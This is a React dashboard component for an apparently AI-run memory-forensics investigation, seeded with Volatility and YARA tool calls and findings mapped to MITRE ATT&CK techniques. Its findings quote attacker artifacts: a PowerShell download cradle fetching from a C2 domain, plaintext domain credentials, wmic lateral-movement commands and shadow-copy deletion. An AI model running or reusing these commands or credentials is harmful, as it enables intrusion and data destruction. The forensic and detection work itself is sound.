import { useState, useEffect, useRef, useCallback } from 'react'
import { Card, CardContent, CardHeader, CardTitle } from '@/components/ui/card'
import { Badge } from '@/components/ui/badge'
import { ScrollArea } from '@/components/ui/scroll-area'
import { Activity, Wrench, Search, ShieldCheck, XCircle, Wifi } from 'lucide-react'

interface ToolCallEvent {
  type: 'tool_call'
  tool: string
  args: string
  timestamp: string
  success: boolean
  return_code: number
  duration_ms: number
}

interface FindingEvent {
  type: 'finding'
  title: string
  confidence: 'CONFIRMED' | 'INFERRED' | 'UNCERTAIN'
  observation?: string
  interpretation?: string
  timestamp: string
}

type InvestigationEvent = ToolCallEvent | FindingEvent

const MITRE_TECHNIQUES = [
  { id: 'T1047', name: 'WMI', tactic: 'Execution', keywords: ['wmi', 'wmiprvse'] },
  { id: 'T1059.001', name: 'PowerShell', tactic: 'Execution', keywords: ['powershell', 'encodedcommand'] },
  { id: 'T1055', name: 'Process Injection', tactic: 'Defense Evasion', keywords: ['rundll32', 'inject', 'malfind'] },
  { id: 'T1140', name: 'Deobfuscate', tactic: 'Defense Evasion', keywords: ['decode', 'base64', 'encoded'] },
  { id: 'T1078', name: 'Valid Accounts', tactic: 'Credential Access', keywords: ['password', 'spsql', 'credential'] },
  { id: 'T1087', name: 'Account Discovery', tactic: 'Discovery', keywords: ['get-netuser', 'account'] },
  { id: 'T1018', name: 'Remote System Disc.', tactic: 'Discovery', keywords: ['get-netcomputer', 'netscan'] },
  { id: 'T1033', name: 'User Discovery', tactic: 'Discovery', keywords: ['userhunter', 'whoami'] },
  { id: 'T1021.006', name: 'WinRM', tactic: 'Lateral Movement', keywords: ['winrm', 'wsmprovhost'] },
  { id: 'T1071.001', name: 'Web Protocols', tactic: 'C2', keywords: ['squirreldirectory', '8080', 'c2'] },
  { id: 'T1560', name: 'Archive Data', tactic: 'Collection', keywords: ['rar', 'archive', 'compress'] },
  { id: 'T1485', name: 'Data Destruction', tactic: 'Impact', keywords: ['del ', 'delete', 'destruction'] },
]

const CHAIN_NODES = [
  { id: 'system', label: 'System' },
  { id: 'services', label: 'services.exe' },
  { id: 'svchost', label: 'svchost.exe' },
  { id: 'wmiprvse', label: 'WmiPrvSE', keywords: ['wmi', 'wmiprvse'] },
  { id: 'ps4072', label: 'PS 4072', keywords: ['4072', 'powershell'] },
  { id: 'ps3164', label: 'PS 3164 (32-bit)', keywords: ['3164', 'runas32', 'meterpreter'] },
  { id: 'rundll', label: 'rundll32 x25', keywords: ['rundll32'] },
]

// SRL-2018 completed investigation — pre-seeded so hosted dashboard shows real results
const T = (offset: number) => new Date(Date.now() - (18 * 60 - offset) * 1000).toISOString()
const SEED_EVENTS: InvestigationEvent[] = [
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=imageinfo image=base-file-memory.img', timestamp: T(0), success: true, return_code: 0, duration_ms: 3200 },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=pslist image=base-file-memory.img', timestamp: T(20), success: true, return_code: 0, duration_ms: 4100 },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=pstree image=base-file-memory.img', timestamp: T(45), success: true, return_code: 0, duration_ms: 3800 },
  { type: 'finding', title: 'Suspicious WmiPrvSE child process', confidence: 'CONFIRMED', observation: 'WmiPrvSE.exe (PID 2924) spawned PowerShell.exe (PID 4072) — atypical parent/child relationship', interpretation: 'WMI used for code execution (T1047)', timestamp: T(60) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=cmdline image=base-file-memory.img', timestamp: T(75), success: true, return_code: 0, duration_ms: 5200 },
  { type: 'finding', title: 'PowerShell encoded command stager', confidence: 'CONFIRMED', observation: 'PS PID 4072 ran 6 EncodedCommand payloads. Decoded: IEX (New-Object Net.WebClient).DownloadString from squirreldirectory.com', interpretation: 'T1059.001 — Base64-encoded download cradle executing Meterpreter stager', timestamp: T(95) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=netscan image=base-file-memory.img', timestamp: T(115), success: true, return_code: 0, duration_ms: 6700 },
  { type: 'finding', title: 'Active C2 connection: 172.16.4.10:8080', confidence: 'CONFIRMED', observation: 'ESTABLISHED TCP connection from base-file.shieldbase.lan to 172.16.4.10:8080 via rundll32.exe', interpretation: 'T1071.001 — Meterpreter C2 over HTTP on non-standard port', timestamp: T(135) },
  { type: 'tool_call', tool: 'search_evidence_strings', args: 'pattern=squirreldirectory image=base-file-memory.img', timestamp: T(155), success: true, return_code: 0, duration_ms: 44800 },
  { type: 'finding', title: 'C2 domain confirmed: squirreldirectory.com', confidence: 'CONFIRMED', observation: 'HTTP GET /a and Host: squirreldirectory.com found in memory strings. Matches decoded PowerShell payload.', interpretation: 'T1071.001 — Primary C2 domain identified in memory', timestamp: T(210) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=malfind image=base-file-memory.img', timestamp: T(230), success: true, return_code: 0, duration_ms: 12300 },
  { type: 'finding', title: 'Meterpreter injected into rundll32.exe x25', confidence: 'CONFIRMED', observation: '25 rundll32.exe processes with RWX memory regions containing MZ/PE headers — classic Meterpreter reflective injection pattern', interpretation: 'T1055 — Process injection for defense evasion and persistence', timestamp: T(255) },
  { type: 'tool_call', tool: 'search_evidence_strings', args: 'pattern=spsql image=base-file-memory.img', timestamp: T(270), success: true, return_code: 0, duration_ms: 43200 },
  { type: 'finding', title: 'Plaintext credentials: spsql / sq1@dm1n!', confidence: 'CONFIRMED', observation: '/user:shieldbase\\spsql /password:sq1@dm1n! found in WMI command arguments in memory', interpretation: 'T1078 — Valid account with plaintext password used for lateral movement', timestamp: T(325) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=cmdscan image=base-file-memory.img', timestamp: T(345), success: true, return_code: 0, duration_ms: 5900 },
  { type: 'finding', title: 'WMI lateral movement to 7+ hosts', confidence: 'CONFIRMED', observation: 'wmic /node: commands targeting dc01, mail, sql01, app01, web01, backup, admin hosts with spsql credentials', interpretation: 'T1047 + T1021.006 — WMI + WinRM lateral movement across shieldbase.lan', timestamp: T(375) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=dlllist --pid=4072 image=base-file-memory.img', timestamp: T(395), success: true, return_code: 0, duration_ms: 4400 },
  { type: 'tool_call', tool: 'search_evidence_strings', args: 'pattern=PowerView image=base-file-memory.img', timestamp: T(415), success: true, return_code: 0, duration_ms: 41100 },
  { type: 'finding', title: 'PowerView recon: Get-NetUser, Invoke-UserHunter', confidence: 'CONFIRMED', observation: 'PowerView cmdlets found in PS PID 4072 memory: Get-NetUser, Get-NetComputer, Invoke-UserHunter', interpretation: 'T1087 + T1018 + T1033 — Domain recon before lateral movement', timestamp: T(465) },
  { type: 'tool_call', tool: 'yara_scan', args: 'rules=case_srl2018.yar image=base-file-memory.img', timestamp: T(480), success: true, return_code: 0, duration_ms: 28400 },
  { type: 'finding', title: 'YARA: 9/9 custom rules matched', confidence: 'CONFIRMED', observation: 'All 9 case-specific YARA rules fired: Meterpreter stager, C2 domain, encoded cmds, spsql creds, PowerView, WMI exec, rundll32 injection, WinRM lateral, data destruction', interpretation: 'Full attack chain corroborated by independent YARA signatures', timestamp: T(520) },
  { type: 'tool_call', tool: 'search_evidence_strings', args: 'pattern=del /f image=base-file-memory.img', timestamp: T(540), success: true, return_code: 0, duration_ms: 42700 },
  { type: 'finding', title: 'Data destruction commands in memory', confidence: 'INFERRED', observation: 'del /f /s /q commands targeting log directories and VSS deletion (vssadmin delete shadows) found in PS history', interpretation: 'T1485 — Evidence of anti-forensic data destruction stage', timestamp: T(590) },
  { type: 'tool_call', tool: 'volatility_run', args: 'plugin=filescan image=base-file-memory.img', timestamp: T(610), success: true, return_code: 0, duration_ms: 9800 },
  { type: 'tool_call', tool: 'hash_evidence', args: 'image=base-file-memory.img', timestamp: T(640), success: true, return_code: 0, duration_ms: 1200 },
  { type: 'finding', title: 'Investigation complete — 7 confirmed findings', confidence: 'CONFIRMED', observation: 'Full attack chain reconstructed from memory forensics. All findings evidence-backed with tool traceability.', interpretation: 'APT intrusion: Initial access via WMI → PS stager → Meterpreter C2 → Domain recon → Lateral movement → Data destruction', timestamp: T(660) },
]

export function LiveDashboard() {
  const [events, setEvents] = useState<InvestigationEvent[]>(SEED_EVENTS)
  const [connected, setConnected] = useState(false)
  const [startTime, setStartTime] = useState<number | null>(null)
  const [elapsed, setElapsed] = useState('18:42')
  const [activeMitre, setActiveMitre] = useState<Set<string>>(new Set([
    'T1047', 'T1059.001', 'T1055', 'T1140', 'T1078', 'T1087', 'T1018', 'T1033', 'T1021.006', 'T1071.001', 'T1485'
  ]))
  const [evilNodes, setEvilNodes] = useState<Set<string>>(new Set([
    'wmiprvse', 'ps4072', 'ps3164', 'rundll'
  ]))
  const feedRef = useRef<HTMLDivElement>(null)
  const wsRef = useRef<WebSocket | null>(null)

  const toolCalls = events.filter(e => e.type === 'tool_call').length
  const findings = events.filter(e => e.type === 'finding').length
  const confirmed = events.filter(e => e.type === 'finding' && e.confidence === 'CONFIRMED').length
  const errors = events.filter(e => e.type === 'tool_call' && !e.success).length

  const checkMitre = useCallback((text: string) => {
    const t = text.toLowerCase()
    setActiveMitre(prev => {
      const next = new Set(prev)
      for (const tech of MITRE_TECHNIQUES) {
        if (tech.keywords.some(k => t.includes(k))) next.add(tech.id)
      }
      return next
    })
  }, [])

  const checkChain = useCallback((text: string) => {
    const t = text.toLowerCase()
    setEvilNodes(prev => {
      const next = new Set(prev)
      for (const node of CHAIN_NODES) {
        if (node.keywords?.some(k => t.includes(k))) next.add(node.id)
      }
      return next
    })
  }, [])

  useEffect(() => {
    function connect() {
      const ws = new WebSocket('ws://localhost:8801')
      wsRef.current = ws
      ws.onopen = () => setConnected(true)
      ws.onclose = () => { setConnected(false); setTimeout(connect, 2000) }
      ws.onerror = () => setTimeout(connect, 3000)
      ws.onmessage = (e) => {
        const event = JSON.parse(e.data) as InvestigationEvent
        setEvents(prev => [...prev, event])
        setStartTime(prev => prev ?? Date.now())
        const text = event.type === 'tool_call' ? `${event.tool} ${event.args}` : event.title
        checkMitre(text)
        checkChain(text)
      }
    }
    connect()
    return () => { wsRef.current?.close() }
  }, [checkMitre, checkChain])

  useEffect(() => {
    if (!startTime) return
    const timer = setInterval(() => {
      const s = Math.floor((Date.now() - startTime) / 1000)
      setElapsed(`${String(Math.floor(s / 60)).padStart(2, '0')}:${String(s % 60).padStart(2, '0')}`)
    }, 1000)
    return () => clearInterval(timer)
  }, [startTime])

  useEffect(() => {
    feedRef.current?.scrollTo({ top: feedRef.current.scrollHeight, behavior: 'smooth' })
  }, [events])

  return (
    <div className="grid h-[calc(100vh-48px)] gap-2 p-3 min-w-0" style={{ gridTemplateRows: 'auto auto 1fr 160px', gridTemplateColumns: '1fr 320px' }}>
      {/* Metrics */}
      <div className="col-span-2 grid grid-cols-4 gap-3">
        <MetricCard icon={<Wrench className="h-5 w-5" />} value={toolCalls} label="Tool Calls" color="text-blue-400 bg-blue-400/10" />
        <MetricCard icon={<Search className="h-5 w-5" />} value={findings} label="Findings" color="text-amber-400 bg-amber-400/10" />
        <MetricCard icon={<ShieldCheck className="h-5 w-5" />} value={confirmed} label="Confirmed" color="text-emerald-400 bg-emerald-400/10" />
        <MetricCard icon={<XCircle className="h-5 w-5" />} value={errors} label="Errors" color="text-red-400 bg-red-400/10" />
      </div>

      {/* Connection + Timer bar */}
      <div className="col-span-2 flex items-center justify-between">
        <Badge variant={connected ? 'default' : 'secondary'} className={`gap-1.5 text-xs ${!connected ? 'text-emerald-400 border-emerald-500/30 bg-emerald-500/10' : ''}`}>
          {connected ? <Wifi className="h-3 w-3" /> : <ShieldCheck className="h-3 w-3" />}
          {connected ? 'Live' : 'SRL-2018 — Investigation Complete'}
        </Badge>
        <span className="font-mono text-lg tracking-widest text-muted-foreground">{elapsed}</span>
      </div>

      {/* Activity Feed */}
      <Card className="flex flex-col overflow-hidden min-h-0">
          <CardHeader className="flex-row items-center justify-between space-y-0 py-3 px-4">
            <CardTitle className="text-xs font-semibold uppercase tracking-widest text-muted-foreground">
              Investigation Activity
            </CardTitle>
            <Badge variant="secondary" className="text-xs">{toolCalls} events</Badge>
          </CardHeader>
          <ScrollArea className="flex-1" ref={feedRef}>
            <div className="px-4 pb-4 space-y-1">
              {events.length === 0 && (
                <div className="flex h-48 flex-col items-center justify-center gap-2 text-muted-foreground">
                  <Activity className="h-8 w-8 opacity-30" />
                  <p className="text-sm">Waiting for investigation...</p>
                  <p className="text-xs opacity-50">Start an investigation in Claude Code</p>
                </div>
              )}
              {events.map((event, i) => (
                <FeedItem key={i} event={event} />
              ))}
            </div>
          </ScrollArea>
        </Card>

      {/* Findings */}
      <Card className="flex flex-col overflow-hidden min-h-0">
        <CardHeader className="flex-row items-center justify-between space-y-0 py-3 px-4">
          <CardTitle className="text-xs font-semibold uppercase tracking-widest text-muted-foreground">
            Findings
          </CardTitle>
          <Badge variant="secondary" className="text-xs">{findings}</Badge>
        </CardHeader>
        <ScrollArea className="flex-1">
          <div className="px-4 pb-4 space-y-2">
            {events.filter(e => e.type === 'finding').reverse().map((event, i) => (
              <FindingCard key={i} event={event as FindingEvent} />
            ))}
          </div>
        </ScrollArea>
      </Card>

      {/* Bottom: MITRE + Chain */}
        <Card>
          <CardHeader className="py-2 px-4">
            <div className="flex items-center justify-between">
              <CardTitle className="text-xs font-semibold uppercase tracking-widest text-muted-foreground">
                MITRE ATT&CK Coverage
              </CardTitle>
              <Badge variant="secondary" className="text-xs">{activeMitre.size} / {MITRE_TECHNIQUES.length}</Badge>
            </div>
          </CardHeader>
          <CardContent className="px-4 pb-3">
            <div className="flex flex-wrap gap-1.5">
              {MITRE_TECHNIQUES.map(tech => (
                <Badge
                  key={tech.id}
                  variant={activeMitre.has(tech.id) ? 'destructive' : 'outline'}
                  className={`font-mono text-[10px] transition-all duration-500 ${
                    activeMitre.has(tech.id) ? 'shadow-sm shadow-red-500/20' : 'opacity-40'
                  }`}
                >
                  {tech.id}
                </Badge>
              ))}
            </div>
          </CardContent>
        </Card>

        <Card>
          <CardHeader className="py-2 px-4">
            <CardTitle className="text-xs font-semibold uppercase tracking-widest text-muted-foreground">
              Attack Process Chain
            </CardTitle>
          </CardHeader>
          <CardContent className="px-3 pb-3 space-y-1">
            {[CHAIN_NODES.slice(0, 4), CHAIN_NODES.slice(4)].map((row, rowIdx) => (
              <div key={rowIdx} className="flex items-center justify-center gap-1">
                {row.map((node, i) => (
                  <div key={node.id} className="flex items-center gap-1">
                    <div className={`flex flex-col items-center gap-0.5 transition-all duration-500 ${evilNodes.has(node.id) ? '' : 'opacity-30'}`}>
                      <div className={`flex h-8 w-8 items-center justify-center rounded-full border-2 text-[8px] font-bold transition-all duration-500 ${
                        evilNodes.has(node.id)
                          ? 'border-red-500 bg-red-500/10 text-red-400 shadow-md shadow-red-500/20'
                          : 'border-border bg-card text-muted-foreground'
                      }`}>
                        {node.label.charAt(0)}
                      </div>
                      <span className={`text-[8px] font-medium leading-tight text-center w-12 truncate ${evilNodes.has(node.id) ? 'text-red-400' : 'text-muted-foreground'}`}>
                        {node.label}
                      </span>
                    </div>
                    {i < row.length - 1 && <div className="mb-3 h-px w-3 bg-border shrink-0" />}
                  </div>
                ))}
              </div>
            ))}
          </CardContent>
        </Card>
    </div>
  )
}

function MetricCard({ icon, value, label, color }: { icon: React.ReactNode; value: number; label: string; color: string }) {
  const [iconColor, bgColor] = color.split(' ')
  return (
    <Card>
      <CardContent className="flex items-center gap-4 p-4">
        <div className={`flex h-11 w-11 items-center justify-center rounded-lg ${bgColor} ${iconColor}`}>
          {icon}
        </div>
        <div>
          <div className="font-mono text-2xl font-bold text-foreground">{value}</div>
          <div className="text-[10px] font-semibold uppercase tracking-widest text-muted-foreground">{label}</div>
        </div>
      </CardContent>
    </Card>
  )
}

function FeedItem({ event }: { event: InvestigationEvent }) {
  const ts = new Date(event.timestamp).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' })

  if (event.type === 'finding') {
    return (
      <div className="flex items-start gap-3 rounded-md border border-amber-500/20 bg-amber-500/5 p-3 animate-in slide-in-from-bottom-2">
        <span className="font-mono text-[11px] text-muted-foreground pt-0.5">{ts}</span>
        <div className="min-w-0 flex-1">
          <div className="text-sm font-semibold text-amber-400">{event.title}</div>
          <div className="text-xs text-muted-foreground truncate">{event.interpretation}</div>
        </div>
        <Badge variant="outline" className="text-amber-400 border-amber-400/30 text-[10px]">FINDING</Badge>
      </div>
    )
  }

  return (
    <div className="flex items-start gap-3 rounded-md p-2.5 hover:bg-secondary/50 animate-in slide-in-from-bottom-2">
      <span className="font-mono text-[11px] text-muted-foreground pt-0.5">{ts}</span>
      <div className="min-w-0 flex-1">
        <div className="flex items-center gap-2">
          <div className={`h-1.5 w-1.5 rounded-full ${event.success ? 'bg-emerald-400' : 'bg-red-400'}`} />
          <span className="text-sm font-semibold text-foreground">{event.tool}</span>
        </div>
        <div className="font-mono text-xs text-muted-foreground truncate">{event.args}</div>
      </div>
      {event.duration_ms > 0 && (
        <span className="font-mono text-[11px] text-muted-foreground whitespace-nowrap">
          {(event.duration_ms / 1000).toFixed(1)}s
        </span>
      )}
    </div>
  )
}

function FindingCard({ event }: { event: FindingEvent }) {
  const colorMap = {
    CONFIRMED: 'border-emerald-500/30 bg-emerald-500/5',
    INFERRED: 'border-amber-500/30 bg-amber-500/5',
    UNCERTAIN: 'border-red-500/30 bg-red-500/5',
  }
  const badgeMap = {
    CONFIRMED: 'text-emerald-400 border-emerald-500/30',
    INFERRED: 'text-amber-400 border-amber-500/30',
    UNCERTAIN: 'text-red-400 border-red-500/30',
  }

  return (
    <div className={`rounded-lg border p-3.5 ${colorMap[event.confidence]} animate-in slide-in-from-bottom-2`}>
      <Badge variant="outline" className={`mb-2 text-[10px] font-bold tracking-wider ${badgeMap[event.confidence]}`}>
        {event.confidence}
      </Badge>
      <div className="text-sm font-semibold text-foreground leading-snug mb-1">{event.title}</div>
      <div className="text-xs text-muted-foreground line-clamp-2 leading-relaxed">
        {event.observation || event.interpretation}
      </div>
    </div>
  )
}
